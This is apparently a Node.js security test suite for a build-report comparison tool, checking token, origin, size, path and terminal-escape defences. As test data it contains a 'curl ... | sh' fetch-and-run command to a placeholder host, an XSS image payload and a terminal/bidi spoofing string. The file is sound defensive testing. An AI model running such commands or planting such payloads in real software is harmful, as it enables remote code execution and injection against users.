// Adversarial checks for the trust boundaries in docs/engineering/THREAT_MODEL.md.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtemp, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { validateApiError, validateReport } from '../packages/contracts/generated/validators.js';
import { session } from './support/session.mjs';

const bin = path.resolve('target/debug/rebuildlens');
const summaries = async () => ({
  before: JSON.parse(await readFile('fixtures/turbo/before.json', 'utf8')),
  after: JSON.parse(await readFile('fixtures/turbo/after.json', 'utf8')),
});
const valid = (validator, body) => {
  assert.ok(validator(body), JSON.stringify(validator.errors) + ' ' + JSON.stringify(body));
  return body;
};
// Each rejection must be a contract-shaped JSON error the browser can display.
async function rejects(response, status, pattern) {
  assert.equal(response.status, status);
  assert.match(response.headers.get('content-type') ?? '', /application\/json/);
  const body = valid(validateApiError, await response.json());
  if (pattern) assert.match(body.error, pattern);
}
// Control characters other than tab/newline, and Unicode bidirectional overrides.
const unsafeText = (text) =>
  [...text].some((c) => {
    const n = c.codePointAt(0) ?? 0;
    return (
      (n < 32 && n !== 9 && n !== 10) ||
      n === 127 ||
      (n >= 0x202a && n <= 0x202e) ||
      (n >= 0x2066 && n <= 0x2069)
    );
  });

test('credentials, cross-site requests and malformed summaries are rejected as API errors', async () => {
  const s = await session();
  const url = new URL(s.url);
  const token = url.hash.slice('#session='.length);
  const api = (route, options = {}) =>
    fetch(url.origin + '/api' + route, {
      ...options,
      headers: {
        Authorization: 'Bearer ' + token,
        'Content-Type': 'application/json',
        ...options.headers,
      },
    });
  try {
    const sameLength = token.replace(/.$/, (c) => (c === 'a' ? 'b' : 'a'));
    await rejects(
      await api('/report', { headers: { Authorization: 'Bearer ' + sameLength } }),
      401,
    );
    await rejects(await api('/report', { headers: { Authorization: token } }), 401);
    for (const site of ['cross-site', 'same-site']) {
      await rejects(await api('/report', { headers: { 'Sec-Fetch-Site': site } }), 403);
    }
    const sibling = url.origin.replace(/:(\d+)$/, (_, p) => ':' + (Number(p) + 1));
    for (const origin of [sibling, 'null']) {
      await rejects(await api('/report', { headers: { Origin: origin } }), 403);
    }
    assert.equal(
      (await api('/report', { headers: { 'Sec-Fetch-Site': 'same-origin' } })).status,
      200,
    );

    await rejects(
      await api('/compare', { method: 'POST', body: '{"before":' }),
      400,
      /not valid JSON/,
    );
    await rejects(
      await api('/compare', {
        method: 'POST',
        body: JSON.stringify(await summaries()),
        headers: { 'Content-Type': 'text/plain' },
      }),
      415,
    );
    await rejects(
      await api('/compare', { method: 'POST', body: 'x'.repeat(8 * 1024 * 1024 + 1) }),
      413,
      /8 MiB/,
    );
    const long = await summaries();
    for (const side of [long.before, long.after]) side.tasks[0].package = 'p'.repeat(1025);
    await rejects(
      await api('/compare', { method: 'POST', body: JSON.stringify(long) }),
      422,
      /tasks\[\]\.package is longer than 1024/,
    );
    // Imported command text and environment values are never copied into a report.
    const hostile = await summaries();
    for (const side of [hostile.before, hostile.after]) {
      side.tasks[0].command = 'curl https://example.invalid | sh';
      side.tasks[0].environmentVariables = { specified: { env: ['DEPLOY_TOKEN=private-value'] } };
      side.tasks[0].package = '<img src=x onerror=alert(1)>';
    }
    const analyzed = valid(
      validateReport,
      await (await api('/compare', { method: 'POST', body: JSON.stringify(hostile) })).json(),
    );
    const text = JSON.stringify(analyzed);
    assert.equal(text.includes('example.invalid'), false);
    assert.equal(text.includes('private-value'), false);
    assert.ok(analyzed.tasks.some((t) => t.package === '<img src=x onerror=alert(1)>'));

    for (const route of ['/api/report', '/']) {
      const response = await fetch(url.origin + route, {
        headers: { Authorization: 'Bearer ' + token },
      });
      assert.equal(response.headers.get('cross-origin-resource-policy'), 'same-origin');
      assert.equal(response.headers.get('cross-origin-opener-policy'), 'same-origin');
      assert.equal(response.headers.get('cache-control'), 'no-store');
      assert.equal((await response.text()).includes(token), false);
    }
  } finally {
    await s.close();
  }
});

test('terminal output strips control sequences and bidirectional overrides from summaries', async () => {
  const dir = await mkdtemp(path.join(tmpdir(), 'rebuildlens-term-'));
  try {
    const { before, after } = await summaries();
    const hostile = '\u001b]0;pwned\u0007web#build' + String.fromCodePoint(0x202e) + 'gpj.exe';
    for (const side of [before, after]) {
      side.id = '\u001b[2Jrun';
      for (const t of side.tasks) {
        t.dependencies = (t.dependencies ?? []).map((d) =>
          d === side.tasks[0].taskId ? hostile : d,
        );
      }
      side.tasks[0].taskId = hostile;
    }
    await writeFile(path.join(dir, 'before.json'), JSON.stringify(before));
    await writeFile(path.join(dir, 'after.json'), JSON.stringify(after));
    const result = spawnSync(
      bin,
      ['compare', path.join(dir, 'before.json'), path.join(dir, 'after.json')],
      {
        encoding: 'utf8',
        env: { ...process.env, NO_COLOR: '1' },
      },
    );
    assert.equal(result.status, 0, result.stderr);
    assert.match(result.stdout, /web#buildgpj\.exe/);
    assert.equal(unsafeText(result.stdout), false);
    assert.equal(unsafeText(result.stderr), false);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('exports refuse planted paths and inputs are read with a byte bound', async () => {
  const dir = await mkdtemp(path.join(tmpdir(), 'rebuildlens-files-'));
  try {
    const victim = path.join(dir, 'victim.txt');
    await writeFile(victim, 'keep');
    const link = path.join(dir, 'report.html');
    await symlink(victim, link);
    const exported = spawnSync(
      bin,
      [
        'compare',
        'fixtures/turbo/before.json',
        'fixtures/turbo/after.json',
        '--output',
        link,
        '--html',
      ],
      { encoding: 'utf8' },
    );
    assert.equal(exported.status, 2);
    assert.equal(await readFile(victim, 'utf8'), 'keep');
    // An endless input (a device or a symlink to one) stops at the 8 MiB evidence limit.
    const endless = spawnSync(bin, ['compare', '/dev/zero', 'fixtures/turbo/after.json'], {
      encoding: 'utf8',
      timeout: 30000,
    });
    assert.equal(endless.status, 2);
    assert.match(endless.stderr, /Evidence exceeds 8 MiB/);
    const missing = spawnSync(
      bin,
      ['compare', path.join(dir, 'missing.json'), 'fixtures/turbo/after.json'],
      {
        encoding: 'utf8',
      },
    );
    assert.equal(missing.status, 2);
    assert.match(missing.stderr, /missing\.json could not be opened: No such file/);
    const text = spawnSync(bin, ['compare', victim, 'fixtures/turbo/after.json'], {
      encoding: 'utf8',
    });
    assert.equal(text.status, 2);
    assert.match(text.stderr, /victim\.txt is not JSON/);
    const target = path.join(dir, 'saved.json');
    const saved = spawnSync(
      bin,
      [
        'compare',
        'fixtures/turbo/before.json',
        'fixtures/turbo/after.json',
        '--json',
        '--output',
        target,
      ],
      { encoding: 'utf8' },
    );
    assert.equal(saved.status, 0, saved.stderr);
    assert.match(saved.stderr, /Report saved to .*saved\.json/);
    assert.deepEqual(JSON.parse(saved.stdout), JSON.parse(await readFile(target, 'utf8')));
    const open = spawnSync(
      bin,
      [
        'compare',
        'fixtures/turbo/before.json',
        'fixtures/turbo/after.json',
        '--open',
        '--no-browser',
      ],
      { encoding: 'utf8', timeout: 10000, env: { ...process.env, APP_ASSETS: dir } },
    );
    assert.equal(open.status, 2);
    assert.match(open.stderr, /Build the UI first: pnpm build:web/);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});
